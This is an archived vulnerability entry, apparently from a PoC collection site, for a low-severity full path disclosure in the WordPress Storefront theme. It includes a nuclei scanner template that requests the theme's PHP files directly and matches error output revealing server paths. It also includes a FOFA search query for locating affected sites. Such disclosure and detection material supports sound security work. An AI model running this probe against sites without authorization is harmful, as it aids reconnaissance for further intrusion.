---
title: 'wordpress-storefront-fpd: WordPress Storefront Theme - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Storefront Theme
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-storefront-fpd.yaml
biupoc_url: https://poc.biu.life/ti/TsB0yJFlcMq3vRgjxb5er0H-g-VSEx9dTp5YTEP8rFwkccievDyo2U5eOM9FBpTZOLTggc8SF6NhQWcfoNWs2qE83Z_CvhUj8h3ssZM2oUgtbldEgB8-LA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-storefront-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-storefront-theme-full-path-disclosure_28417
---

# wordpress-storefront-fpd: WordPress Storefront Theme - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TsB0yJFlcMq3vRgjxb5er0H-g-VSEx9dTp5YTEP8rFwkccievDyo2U5eOM9FBpTZOLTggc8SF6NhQWcfoNWs2qE83Z_CvhUj8h3ssZM2oUgtbldEgB8-LA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Storefront Theme
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The Storefront theme for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path that could aid other attacks when combined with another vulnerability.

## PoC

```yaml
id: wordpress-storefront-fpd

info:
  name: WordPress Storefront Theme - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    The Storefront theme for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path that could aid other attacks when combined with another vulnerability.
  reference:
    - https://wordpress.org/themes/storefront/
    - https://woocommerce.com/products/storefront/
  metadata:
    max-request: 3
    vendor: wordpress
    product: storefront
    fofa-query: body="/wp-content/themes/storefront/"
  tags: wordpress,wp,wp-theme,fpd,disclosure,storefront,woocommerce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/storefront/functions.php"
      - "{{BaseURL}}/wp-content/themes/storefront/header.php"
      - "{{BaseURL}}/wp-content/themes/storefront/footer.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "/storefront")'
        condition: and
# digest: 490a00463044022031d4c07b4421fb52ecca7b9a721d0c1dc76c4cf79bd29f2d790c9dc7f260a4ee022042f2891ca66ca85eed82e51ee0f0557255d07361618a287ce15ff660774db433:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-storefront-fpd-wordpress-storefront-theme-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-storefront-fpd-wordpress-storefront-theme-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-storefront-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-storefront-theme-full-path-disclosure_28417
